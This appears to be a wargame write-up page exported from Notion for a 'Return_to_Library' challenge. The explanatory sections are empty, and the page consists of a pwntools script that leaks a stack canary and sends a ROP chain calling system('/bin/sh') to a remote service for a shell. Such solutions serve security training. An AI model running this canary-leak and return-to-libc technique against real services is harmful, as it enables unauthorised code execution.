---
title: "Return_to_Library"
date: 2026-12-04
summary: "Re"
tags: ["Wargame"]
updated: 2026-12-04
# 이 파일은 Notion 에서 만들어졌습니다. 직접 고치면 다음 동기화에 덮입니다.
# 원본: https://app.notion.com/p/Return_to_Library-42c830f66e3d805c9585e7539b2dcc04
---
# Structure
# Vuln
# Exploit
```python
from pwn import *

# p = process('./rtl')
p = remote(HOST, PORT)

e = ELF('./rtl')
system = p64(e.plt['system'])
binsh = p64(next(e.search(b'/bin/sh')))
pop_rdi_ret = p64(0x400853)
ret = p64(0x400596)

p.sendlineafter(b'Buf: ', b'A'*0x38)
p.recvline()
leaked = (b'\x00' + p.recvn(7))

payload = (b'A'*0x38)+leaked+(b'A'*0x8)+pop_rdi_ret+binsh+ret+system
p.sendline(payload)
p.interactive()
```
<empty-block/>
![](7ab0c93cf6.png)
<empty-block/>
<empty-block/>
# Notes
<empty-block/>
